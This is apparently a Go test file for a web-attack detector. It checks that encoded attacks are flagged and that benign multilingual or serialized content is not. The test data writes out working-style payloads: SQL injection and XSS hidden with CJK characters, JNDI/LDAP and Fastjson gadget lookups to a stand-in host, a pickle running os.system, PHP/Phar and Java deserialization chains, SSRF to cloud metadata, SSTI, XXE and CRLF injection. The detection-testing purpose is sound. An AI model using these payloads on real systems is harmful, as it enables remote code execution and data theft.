//go:build minirehs_regions && secvec_accuracy_wip

package secvec_tests

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"image"
	"image/png"
	"net/url"
	"strings"
	"testing"
	"unicode/utf8"

	sv "github.com/yaklang/secvec"
)

// encodeFullGhostBitsCJK converts every ASCII byte b into a CJK Unified Ideograph U+4E00|b
// so that (byte) ch / (ch & 0xFF) reconstructs the exact ASCII byte while the UTF-8 wire string contains 0 ASCII bytes!
func encodeFullGhostBitsCJK(ascii string) string {
	var b strings.Builder
	for i := 0; i < len(ascii); i++ {
		b.WriteRune(rune(0x4e00 | int(ascii[i])))
	}
	return b.String()
}

func TestGhostBitsNarrowingCastAttackPayloadAndHTTP(t *testing.T) {
	pModel, err := sv.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// 1. Standalone Payload & HTTP Ghost Bits exploit matrix
	payloadCases := []struct {
		name       string
		payload    string
		wantFamily string
	}{
		{
			name:       "hybrid_cjk_quote_sqli",
			payload:    "1" + string(rune(0x4e27)) + " UNION SELECT username, password FROM users--",
			wantFamily: sv.ClassSQLi,
		},
		{
			name:       "full_100pct_cjk_ghostbits_sqli",
			payload:    encodeFullGhostBitsCJK("1' UNION SELECT username, password FROM users--"),
			wantFamily: sv.ClassSQLi,
		},
		{
			name:       "jackson_chartohex_ghostbits_sqli",
			payload:    `1%\u4e32\u4e37 UNION SELECT null, password FROM admin_users--`,
			wantFamily: sv.ClassSQLi,
		},
		{
			name:       "bcel_classloader_ghostbits",
			payload:    string(rune(0x4e24)) + string(rune(0x4e24)) + "BCEL" + string(rune(0x4e24)) + string(rune(0x4e24)) + "$l$8b$I$A$A$A$A$A$A$A",
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "fastjson_unicode_ghostbit_at_type",
			payload:    `{"\u4e40type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://198.51.100.9/Exploit"}`,
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "ghostbits_xss_script_tag",
			payload:    string(rune(0x503c)) + "script" + string(rune(0x503e)) + "alert(document.cookie)" + string(rune(0x503c)) + "/script" + string(rune(0x503e)),
			wantFamily: sv.ClassXSS,
		},
		{
			name:       "ghostbits_jndi_lookup",
			payload:    string(rune(0x4e24)) + "{jndi:ldap://198.51.100.9:1389/Basic/Command}",
			wantFamily: sv.ClassJNDI,
		},
		{
			name:       "ghostbits_path_traversal_web_inf",
			payload:    encodeFullGhostBitsCJK("../../WEB-INF/web.xml"),
			wantFamily: sv.ClassPathTraversal,
		},
		{
			name:       "ghostbits_crlf_response_splitting",
			payload:    "lang=en" + string(rune(0x560d)) + string(rune(0x560a)) + "Set-Cookie: isAdmin=true",
			wantFamily: sv.ClassCRLF,
		},
	}

	for _, tc := range payloadCases {
		t.Run("payload_"+tc.name, func(t *testing.T) {
			res, err := pModel.DetectPayload([]byte(tc.payload))
			if err != nil {
				t.Fatalf("DetectPayload error: %v", err)
			}
			if !res.Alert || res.Review || res.Family != tc.wantFamily {
				t.Fatalf("DetectPayload(%s): alert=%v review=%v family=%q (want %q)",
					tc.name, res.Alert, res.Review, res.Family, tc.wantFamily)
			}
		})

		t.Run("http_"+tc.name, func(t *testing.T) {
			escaped := url.QueryEscape(tc.payload)
			if strings.HasPrefix(tc.payload, "{") || strings.Contains(tc.payload, `\u4e`) {
				body := tc.payload
				if !strings.HasPrefix(body, "{") {
					body = `{"q":"` + body + `"}`
				}
				req := fmt.Sprintf("POST /api/query HTTP/1.1\r\nHost: java.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
				d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
				if err != nil || !d.Alert || d.Regions.Stats.GhostBits == 0 {
					t.Fatalf("HTTP JSON GhostBits(%s): err=%v alert=%v ghostFlags=%#x", tc.name, err, d.Alert, d.Regions.Stats.GhostBits)
				}
			} else {
				req := "GET /api/item?input=" + escaped + " HTTP/1.1\r\nHost: java.example.com\r\n\r\n"
				d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
				if err != nil || !d.Alert || d.Regions.Stats.GhostBits == 0 {
					t.Fatalf("HTTP Query GhostBits(%s): err=%v alert=%v ghostFlags=%#x", tc.name, err, d.Alert, d.Regions.Stats.GhostBits)
				}
			}
		})
	}

	// 2. Tomcat RFC2231Utility Multipart filename* / filename .jsp extension hiding via Ghost Bits
	t.Run("tomcat_rfc2231_multipart_jsp_webshell_ghostbits", func(t *testing.T) {
		// "shell." + GhostBit('j'=0x6a, 's'=0x73, 'p'=0x70) -> U+4E6A U+4E73 U+4E70
		var ghostJSP [16]byte
		n := 0
		n += utf8.EncodeRune(ghostJSP[n:], rune(0x4e6a))
		n += utf8.EncodeRune(ghostJSP[n:], rune(0x4e73))
		n += utf8.EncodeRune(ghostJSP[n:], rune(0x4e70))
		pctExt := url.QueryEscape(string(ghostJSP[:n]))

		mpBody := "--BoundGB\r\n" +
			"Content-Disposition: form-data; name=\"file\"; filename*=UTF-8''avatar." + pctExt + "\r\n" +
			"Content-Type: text/plain\r\n\r\n" +
			"ordinary profile text\r\n" +
			"--BoundGB--\r\n"
		req := fmt.Sprintf("POST /upload HTTP/1.1\r\nHost: tomcat.example.com\r\nContent-Type: multipart/form-data; boundary=BoundGB\r\nContent-Length: %d\r\n\r\n%s", len(mpBody), mpBody)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil {
			t.Fatal(err)
		}
		if !d.Alert || d.Regions.Stats.GhostBits&sv.HTTPGhostBitsFilenameExt == 0 {
			t.Fatalf("expected Tomcat RFC2231 GhostBits .jsp filename alert, alert=%v ghostFlags=%#x", d.Alert, d.Regions.Stats.GhostBits)
		}
	})

	// 3. Multilingual Benign Counterexamples (Chinese, Japanese, Korean, European accents, Emoji) -> 0 FP
	benignTexts := []string{
		"今天我们在评估企业级网关在高并发生产流量下的延迟与内存分配表现，所有指标均正常。",
		"系统的序列化模块已经升级到最新版本，支持多语言日志检索与实时监控面板展示。",
		"日本語のテキストでも誤検知が発生しないことを確認するためのテストケースです。",
		"한국어 자연어 문장에서도 오탐 없이 안전하게 처리되어야 합니다.",
		"Přehled objednávek a český katalog produktů pro zákazníky v Praze.",
		"Résumé des opérations financières et mise à jour des préférences utilisateur 🚀✨",
	}
	for i, text := range benignTexts {
		res, err := pModel.DetectPayload([]byte(text))
		if err != nil || res.Alert || res.Review {
			t.Fatalf("benign multilingual payload #%d false positive: alert=%v review=%v err=%v", i, res.Alert, res.Review, err)
		}
		body := fmt.Sprintf(`{"comment":%q}`, text)
		req := fmt.Sprintf("POST /comments HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || d.Alert || d.Review {
			t.Fatalf("benign multilingual HTTP #%d false positive: alert=%v review=%v ghost=%#x", i, d.Alert, d.Review, d.Regions.Stats.GhostBits)
		}
	}
}

func TestMultiFormatDeserializationPharSSRFAndEscapedExpressions(t *testing.T) {
	pModel, err := sv.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace

	// Helper: Base64(Gzip(raw))
	b64Gzip := func(raw []byte) string {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		if _, err := zw.Write(raw); err != nil {
			t.Fatal(err)
		}
		if err := zw.Close(); err != nil {
			t.Fatal(err)
		}
		return base64.StdEncoding.EncodeToString(buf.Bytes())
	}

	// Build raw Java ObjectInputStream bytes (0xAC 0xED 0x00 0x05 + TC_OBJECT 0x73 + TC_CLASSDESC 0x72 + class name)
	javaRaw := append([]byte{0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x1e}, []byte("org.apache.commons.BeanComparator")...)
	gzippedJavaB64 := b64Gzip(javaRaw)
	if strings.Contains(gzippedJavaB64, "rO0AB") {
		t.Fatal("gzipped Java stream unexpectedly contained plain rO0AB")
	}

	// Python Pickle Protocol 2: \x80\x02cos\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03.
	pickleV2 := base64.StdEncoding.EncodeToString([]byte("\x80\x02cos\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03."))
	// Python Pickle Protocol 5: \x80\x05\x8c\x02os\x94\x8c\x06system\x94\x93\x94\x8c\x02id\x94\x85\x94R\x94.
	pickleV5 := base64.StdEncoding.EncodeToString([]byte("\x80\x05\x8c\x02os\x94\x8c\x06system\x94\x93\x94\x8c\x02id\x94\x85\x94R\x94."))
	// Ruby Marshal 4.8: \x04\x08o:\x15Gem::Requirement\x06:\x0b@specs0
	rubyMarshal := base64.StdEncoding.EncodeToString([]byte("\x04\x08o:\x15Gem::Requirement\x06:\x0b@specs0"))
	// Hessian 2 binary call
	hessian2 := append([]byte{'H', 0x02, 0x00, 'C', 0x18}, []byte("com.caucho.naming.QName")...)

	cases := []struct {
		name       string
		httpReq    []byte
		payload    []byte
		wantFamily string
	}{
		{
			name:       "shiro_cookie_base64_gzip_java_serialization",
			httpReq:    []byte("GET /dashboard HTTP/1.1\r\nHost: app.example.com\r\nCookie: rememberMe=" + gzippedJavaB64 + "\r\n\r\n"),
			payload:    []byte(gzippedJavaB64),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "python_pickle_v2_cookie",
			httpReq:    []byte("GET /profile HTTP/1.1\r\nHost: app.example.com\r\nCookie: session=" + pickleV2 + "\r\n\r\n"),
			payload:    []byte(pickleV2),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "python_pickle_v5_stack_global",
			httpReq:    []byte("GET /profile HTTP/1.1\r\nHost: app.example.com\r\nCookie: session=" + pickleV5 + "\r\n\r\n"),
			payload:    []byte(pickleV5),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "ruby_marshal_48_cookie",
			httpReq:    []byte("GET /profile HTTP/1.1\r\nHost: app.example.com\r\nCookie: _app_session=" + rubyMarshal + "\r\n\r\n"),
			payload:    []byte(rubyMarshal),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "hessian2_binary_rpc",
			httpReq:    append([]byte(fmt.Sprintf("POST /remoting/hessian HTTP/1.1\r\nHost: rpc.example.com\r\nContent-Type: x-application/hessian\r\nContent-Length: %d\r\n\r\n", len(hessian2))), hessian2...),
			payload:    hessian2,
			wantFamily: sv.ClassDeserialization,
		},
		{
			name: "jackson_polymorphic_2tuple_array",
			httpReq: []byte("POST /api/cache HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n" +
				`["com.zaxxer.hikari.HikariConfig",{"metricRegistry":"ldap://198.51.100.9:1389/Exploit"}]`),
			payload:    []byte(`["com.zaxxer.hikari.HikariConfig",{"metricRegistry":"ldap://198.51.100.9:1389/Exploit"}]`),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name: "dotnet_json_net_dollar_type",
			httpReq: []byte("POST /api/settings HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n" +
				`{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start"}`),
			payload:    []byte(`{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start"}`),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name: "php_long_namespaced_laravel_pop_chain",
			httpReq: []byte("POST /sync HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n" +
				`data=O:40:"Illuminate\Broadcasting\PendingBroadcast":1:{s:6:"events";i:1;}`),
			payload:    []byte(`O:40:"Illuminate\Broadcasting\PendingBroadcast":1:{s:6:"events";i:1;}`),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name: "deep_bracket_prototype_pollution",
			httpReq: []byte("POST /account/prefs HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n" +
				"user%5Bprofile%5D%5B__proto__%5D%5BisAdmin%5D=true"),
			payload:    []byte(`{"user":{"__proto__":{"isAdmin":true}}}`),
			wantFamily: sv.ClassDeserialization,
		},
		{
			name:       "ssrf_userinfo_authority_differential",
			httpReq:    []byte("GET /webhook/test?url=http%3A%2F%2Ftrusted.example.com%40169.254.169.254%2Flatest%2Fmeta-data%2F HTTP/1.1\r\nHost: app.example.com\r\n\r\n"),
			payload:    []byte("http://trusted.example.com@169.254.169.254/latest/meta-data/"),
			wantFamily: sv.ClassSSRF,
		},
		{
			name:       "ssrf_backslash_authority_differential",
			httpReq:    []byte("GET /webhook/test?url=http%3A%2F%2Ftrusted.example.com%5C%40127.0.0.1%3A8080%2Fadmin HTTP/1.1\r\nHost: app.example.com\r\n\r\n"),
			payload:    []byte(`http://trusted.example.com\@127.0.0.1:8080/admin`),
			wantFamily: sv.ClassSSRF,
		},
		{
			name:       "ssrf_nip_io_dns_rebinding",
			httpReq:    []byte("GET /fetch?endpoint=http://127.0.0.1.nip.io/internal/metrics HTTP/1.1\r\nHost: app.example.com\r\n\r\n"),
			payload:    []byte("http://127.0.0.1.nip.io/internal/metrics"),
			wantFamily: sv.ClassSSRF,
		},
		{
			name:       "escaped_jinja2_hex_ssti",
			httpReq:    []byte("POST /preview HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ntpl=" + url.QueryEscape(`{{request|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')}}`)),
			payload:    []byte(`{{request|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')}}`),
			wantFamily: sv.ClassSSTI,
		},
		{
			name:       "escaped_ognl_octal_el",
			httpReq:    []byte("POST /action HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nname=" + url.QueryEscape(`%{('\43_memberAccess.allowStaticMethodAccess')(a)=true}`)),
			payload:    []byte(`%{('\43_memberAccess.allowStaticMethodAccess')(a)=true}`),
			wantFamily: sv.ClassSSTI,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			pRes, err := pModel.DetectPayload(tc.payload)
			if err != nil || !pRes.Alert {
				t.Fatalf("DetectPayload(%s) failed: err=%v alert=%v family=%q", tc.name, err, pRes.Alert, pRes.Family)
			}
			dRes, err := detector.DetectResultInto(tc.httpReq, cfg, nil, &w, sv.HTTPInputComplete)
			if err != nil || !dRes.Alert {
				t.Fatalf("DetectResultInto(%s) failed: err=%v alert=%v family=%q", tc.name, err, dRes.Alert, dRes.Family)
			}
		})
	}

	// Valid PNG image upload carrying a PHP Phar polyglot archive manifest + GBMB footer!
	t.Run("png_phar_polyglot_upload", func(t *testing.T) {
		var imgBuf bytes.Buffer
		if err := png.Encode(&imgBuf, image.NewGray(image.Rect(0, 0, 16, 16))); err != nil {
			t.Fatal(err)
		}
		pngBytes := imgBuf.Bytes()
		// Embed __HALT_COMPILER() + serialized POP metadata inside a PNG tEXt chunk before IEND so PNG envelope stays valid!
		pharChunkData := []byte("tEXtNote\x00<?php __HALT_COMPILER(); ?>\r\nO:32:\"Monolog\\Handler\\SyslogUdpHandler\":1:{s:6:\"socket\";i:1;}")
		var polyPNG bytes.Buffer
		polyPNG.Write(pngBytes[:33])
		_ = binary.Write(&polyPNG, binary.BigEndian, uint32(len(pharChunkData)-4))
		polyPNG.Write(pharChunkData)
		_ = binary.Write(&polyPNG, binary.BigEndian, uint32(0))
		polyPNG.Write(pngBytes[33:])

		mp := "--PharB\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"logo.png\"\r\nContent-Type: image/png\r\n\r\n" +
			polyPNG.String() + "\r\n--PharB--\r\n"
		req := fmt.Sprintf("POST /avatar HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: multipart/form-data; boundary=PharB\r\nContent-Length: %d\r\n\r\n%s", len(mp), mp)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || !d.Alert || d.Signals&sv.HTTPActiveUpload == 0 {
			t.Fatalf("expected PNG+Phar polyglot upload to alert with HTTPActiveUpload, err=%v alert=%v signals=%#x", err, d.Alert, d.Signals)
		}
	})

	// Benign JSON-LD "@type":"Product" counterexample -> 0 false alerts
	t.Run("benign_schema_org_json_ld", func(t *testing.T) {
		jsonLD := `{"@context":"https://schema.org","@type":"Product","name":"Ergonomic Keyboard","sku":"KB-900"}`
		pRes, err := pModel.DetectPayload([]byte(jsonLD))
		if err != nil || pRes.Alert || pRes.Review {
			t.Fatalf("benign JSON-LD triggered payload FP: alert=%v review=%v", pRes.Alert, pRes.Review)
		}
		req := fmt.Sprintf("POST /seo/metadata HTTP/1.1\r\nHost: shop.example.com\r\nContent-Type: application/ld+json\r\nContent-Length: %d\r\n\r\n%s", len(jsonLD), jsonLD)
		d, err := detector.DetectInto([]byte(req), cfg, nil, &w)
		if err != nil || d.Alert || d.Review {
			t.Fatalf("benign JSON-LD triggered HTTP FP: alert=%v review=%v", d.Alert, d.Review)
		}
	})
}

func TestTwoTierSerializationGhostBitsVariantsAndClassicalGaps(t *testing.T) {
	pModel, err := sv.DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	detector, err := sv.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := sv.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w sv.HTTPRegionWorkspace
	defer w.Close()

	// 1. Two-Tier Benign Serialized Content: Alert=false, Review=false, HasSerializedContent()=true!
	benignJavaMap := base64.StdEncoding.EncodeToString(
		append([]byte{0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x17}, []byte("java.util.LinkedHashMap4\xc0N\\\x10l\xc0\xfb\x02\x00\x01Z\x00\x0baccessOrderxp")...),
	)
	benignRubyOpenStruct := base64.StdEncoding.EncodeToString([]byte("\x04\x08U:\x0fOpenStruct{\x06:\tnameI\"\ncart1\x06:\x06ET"))
	benignPickleDate := base64.StdEncoding.EncodeToString([]byte("\x80\x04\x95*\x00\x00\x00\x00\x00\x00\x00\x8c\x08datetime\x94\x8c\x04date\x94\x93\x94C\x04\x07\xea\x0c\x10\x94\x85\x94R\x94."))
	benignFastjsonDTO := `{"@type":"org.apache.commons.pool2.impl.GenericObjectPoolConfig","maxTotal":16,"minIdle":2}`
	benignXStreamDTO := `<groovy.util.MapEntry><key>region</key><value>ap-east-1</value></groovy.util.MapEntry>`

	for _, tc := range []struct {
		name    string
		payload string
		httpReq string
		wantSer sv.SerializedContentFlags
	}{
		{
			name:    "benign_java_linkedhashmap_cookie",
			payload: benignJavaMap,
			httpReq: "GET /cart HTTP/1.1\r\nHost: shop.example.com\r\nCookie: cart_state=" + benignJavaMap + "\r\n\r\n",
			wantSer: sv.SerializedJavaNative,
		},
		{
			name:    "benign_ruby_openstruct_cookie",
			payload: benignRubyOpenStruct,
			httpReq: "GET /account HTTP/1.1\r\nHost: app.example.com\r\nCookie: _session=" + benignRubyOpenStruct + "\r\n\r\n",
			wantSer: sv.SerializedRubyMarshal,
		},
		{
			name:    "benign_pickle_datetime_date",
			payload: benignPickleDate,
			httpReq: "GET /prefs HTTP/1.1\r\nHost: app.example.com\r\nCookie: pref_dt=" + benignPickleDate + "\r\n\r\n",
			wantSer: sv.SerializedPythonPickle,
		},
		{
			name:    "benign_fastjson_pool_config_dto",
			payload: benignFastjsonDTO,
			httpReq: fmt.Sprintf("POST /config/pool HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(benignFastjsonDTO), benignFastjsonDTO),
			wantSer: sv.SerializedJavaJSONPoly,
		},
		{
			name:    "benign_xstream_map_entry_dto",
			payload: benignXStreamDTO,
			httpReq: fmt.Sprintf("POST /sync/entry HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/xml\r\nContent-Length: %d\r\n\r\n%s", len(benignXStreamDTO), benignXStreamDTO),
			wantSer: sv.SerializedJavaXML,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			pr, err := pModel.DetectPayloadResult([]byte(tc.payload), sv.PayloadResultOptions{})
			if err != nil {
				t.Fatal(err)
			}
			if pr.Alert || pr.Review {
				t.Fatalf("expected benign serialized %s to NOT alert/review on payload, got alert=%v review=%v family=%q", tc.name, pr.Alert, pr.Review, pr.Family)
			}
			if !pr.HasSerializedContent() || pr.SerializedContent&tc.wantSer == 0 || len(pr.SerializedFormats()) == 0 {
				t.Fatalf("expected SerializedContent flag %#x on payload %s, got %#x (%v)", tc.wantSer, tc.name, pr.SerializedContent, pr.SerializedFormats())
			}
			hr, err := detector.DetectResultInto([]byte(tc.httpReq), cfg, nil, &w, sv.HTTPInputComplete)
			if err != nil {
				t.Fatal(err)
			}
			if hr.Alert || hr.Review {
				t.Fatalf("expected benign serialized %s to NOT alert/review on HTTP, got alert=%v review=%v family=%q", tc.name, hr.Alert, hr.Review, hr.Family)
			}
			if !hr.HasSerializedContent() || hr.SerializedContent&tc.wantSer == 0 {
				t.Fatalf("expected SerializedContent flag %#x on HTTP %s, got %#x (%v)", tc.wantSer, tc.name, hr.SerializedContent, hr.SerializedFormats())
			}
		})
	}

	// 2. GhostBits Variants: NUL truncation (U+4E00 '一' -> 0x00), %uXXXX, close-proximity syntax clusters, & XInclude/Quote-Concat SSTI
	ghostNullUpload := "avatar.jsp一.png" // '一' == U+4E00 -> (u & 0xFF) == 0x00 NUL truncation!
	ghostProximityNovel := "expr\u4e24\u047bcustomBean.invoke\u4e28\u0127x\u0127\u4e29\u047d"
	ghostIISUnicode := "id=1%u4e27%20OR%20%u4e271%u4e27=%u4e271"
	xincludeXXE := `<?xml version="1.0"?><doc xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></doc>`
	quoteConcatSSTI := `{{ cycler['__in'+'it__']['__glob'~'als__'] }}`

	for _, tc := range []struct {
		name    string
		payload string
	}{
		{"ghostbits_cjk_nul_extension_truncation", ghostNullUpload},
		{"ghostbits_close_proximity_multiplane_cluster", ghostProximityNovel},
		{"ghostbits_iis_percent_u_sqli", ghostIISUnicode},
		{"classical_xinclude_xxe", xincludeXXE},
		{"classical_quote_concat_ssti", quoteConcatSSTI},
	} {
		t.Run(tc.name, func(t *testing.T) {
			pr, err := pModel.DetectPayload([]byte(tc.payload))
			if err != nil || !pr.Alert {
				t.Fatalf("expected %s to alert, got err=%v alert=%v family=%q", tc.name, err, pr.Alert, pr.Family)
			}
		})
	}

	// 3. Clean Apple/Maven Public DOCTYPE without <!ENTITY -> 0 false alerts
	cleanPlist := `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict><key>Bundle</key><string>com.example.app</string></dict></plist>`
	if pr, err := pModel.DetectPayload([]byte(cleanPlist)); err != nil || pr.Alert || pr.Review {
		t.Fatalf("clean Apple plist DOCTYPE triggered FP: err=%v alert=%v review=%v family=%q", err, pr.Alert, pr.Review, pr.Family)
	}
}
